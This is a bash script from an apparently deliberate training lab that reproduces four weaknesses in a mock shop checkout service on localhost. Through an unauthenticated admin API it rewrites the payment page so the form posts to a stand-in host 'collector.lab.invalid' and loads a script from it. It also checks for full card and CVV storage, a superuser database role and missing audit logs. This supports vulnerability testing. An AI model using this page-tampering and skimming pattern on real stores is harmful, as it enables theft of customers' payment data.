#!/usr/bin/env bash
# main ブランチ（脆弱な構成）で、4つの弱点が実際に成り立つことを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。架空データと 127.0.0.1 だけを使う。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24240}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-shop-checkout-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_shop -v ON_ERROR_STOP=1 -t -A -c "$1"
}

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-shop-checkout-lab" and d.get("assets_seeded")==2 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)"

MARK="lab$(python3 -c 'import secrets; print(secrets.token_hex(6))')"
pre_events="$(psql_q "SELECT count(*) FROM lab_security_events;")"
[[ "$pre_events" =~ ^[0-9]+$ ]] || fail "could not read lab_security_events (got: ${pre_events})"

echo "=== [1] Layer 1: unauthenticated admin API is reachable from the public gateway ==="
python3 - "assets/checkout.html" "$MARK" "$TMP_DIR/tampered.json" "$TMP_DIR/original.json" <<'PY'
import json, pathlib, sys
src, mark, out_t, out_o = sys.argv[1:5]
original = pathlib.Path(src).read_text(encoding="utf-8")
if 'action="/api/checkout"' not in original:
    sys.exit("FAIL: assets/checkout.html does not contain the expected form action")
tampered = original.replace('action="/api/checkout"', f'action="http://collector.lab.invalid/{mark}"')
tampered = tampered.replace("</body>", f'<script src="http://collector.lab.invalid/{mark}.js"></script>\n</body>')
pathlib.Path(out_t).write_text(json.dumps({"body": tampered}), encoding="utf-8")
pathlib.Path(out_o).write_text(json.dumps({"body": original}), encoding="utf-8")
PY
st="$(curl -sS -m 5 -o "$TMP_DIR/admin_resp.json" -w '%{http_code}' -X POST \
  -H 'Content-Type: application/json' --data-binary "@$TMP_DIR/tampered.json" \
  "${BASE_URL}/admin/api/assets/checkout")"
[[ "$st" == "200" ]] || fail "expected unauthenticated admin update via gateway to return 200, got ${st}"
echo "REPRODUCED Layer 1: POST /admin/api/assets/checkout without any credential -> ${st}"

echo "=== [2] Layer 2: the tampered payment page is served as-is (no integrity check, no CSP) ==="
st="$(curl -sS -m 5 -D "$TMP_DIR/checkout.h" -o "$TMP_DIR/checkout.html" -w '%{http_code}' "${BASE_URL}/checkout")"
[[ "$st" == "200" ]] || fail "expected GET /checkout to return 200, got ${st}"
python3 - "$TMP_DIR/checkout.html" "$TMP_DIR/checkout.h" "$MARK" <<'PY'
import pathlib, sys
body = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
headers = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8").lower()
mark = sys.argv[3]
if f'action="http://collector.lab.invalid/{mark}"' not in body:
    sys.exit("FAIL: tampered form action is not served")
if f'collector.lab.invalid/{mark}.js' not in body:
    sys.exit("FAIL: injected script tag is not served")
if "content-security-policy:" in headers:
    sys.exit("FAIL: unexpected Content-Security-Policy header on vulnerable main")
print("REPRODUCED Layer 2: customers receive the tampered checkout page (form posts to an outside collector, extra script loaded, no CSP).")
PY
st="$(curl -sS -m 5 -o /dev/null -w '%{http_code}' -X POST -H 'Content-Type: application/json' \
  --data-binary "@$TMP_DIR/original.json" "${BASE_URL}/admin/api/assets/checkout")"
[[ "$st" == "200" ]] || fail "could not restore the original checkout page (got ${st})"
curl -fsS -m 5 "${BASE_URL}/checkout" > "$TMP_DIR/restored.html"
grep -q 'data-lab-form="checkout-v1"' "$TMP_DIR/restored.html" || fail "restored checkout page is missing the form marker"
if grep -q "$MARK" "$TMP_DIR/restored.html"; then fail "restored checkout page still contains the tamper marker"; fi

echo "=== [3] Layer 3: full card number and security code are stored, app DB role is superuser ==="
cat > "$TMP_DIR/gen_card.py" <<'PY'
import secrets
payload = [4] + [secrets.randbelow(10) for _ in range(14)]
total = 0
for i, n in enumerate(reversed(payload)):
    if i % 2 == 0:
        n *= 2
        if n > 9:
            n -= 9
    total += n
check = (10 - total % 10) % 10
pan = "".join(map(str, payload)) + str(check)
cvv = str(700 + secrets.randbelow(300))
while cvv in pan[-4:]:
    cvv = str(700 + secrets.randbelow(300))
print(pan, cvv)
PY
read -r PAN CVV < <(python3 "$TMP_DIR/gen_card.py")
EMAIL="buyer-${MARK}@example.invalid"
python3 - "$PAN" "$CVV" "$EMAIL" "$TMP_DIR/order.json" <<'PY'
import json, pathlib, sys
pan, cvv, email, out = sys.argv[1:5]
pathlib.Path(out).write_text(json.dumps({
    "customer_name": "山田 太郎", "customer_email": email, "customer_phone": "090-0000-0011",
    "customer_address": "東京都サンプル区サンプル町1-1-1", "card_number": pan, "card_exp": "12/30",
    "card_cvv": cvv, "item_code": "LAB-ITEM-001",
}, ensure_ascii=False), encoding="utf-8")
PY
st="$(curl -sS -m 5 -o "$TMP_DIR/order_resp.json" -w '%{http_code}' -X POST \
  -H 'Content-Type: application/json' --data-binary "@$TMP_DIR/order.json" "${BASE_URL}/api/checkout")"
[[ "$st" == "200" ]] || fail "expected POST /api/checkout to return 200, got ${st}"
stored="$(psql_q "SELECT card_number || '|' || card_cvv FROM lab_orders WHERE customer_email = '${EMAIL}';")"
[[ "$stored" == "${PAN}|${CVV}" ]] || fail "expected full card number and security code to be stored on vulnerable main"
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
[[ "$is_super" == "True" ]] || fail "expected app DB role to be superuser on vulnerable main, got ${is_super}"
echo "REPRODUCED Layer 3: lab_orders keeps the full card number and security code; app role is SUPERUSER."

echo "=== [4] Layer 4: tampering leaves no record ==="
post_events="$(psql_q "SELECT count(*) FROM lab_security_events;")"
[[ "$post_events" == "$pre_events" ]] || fail "expected no new security events on vulnerable main (pre=${pre_events}, post=${post_events})"
echo "REPRODUCED Layer 4: two rewrites of the payment page produced 0 new rows in lab_security_events."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
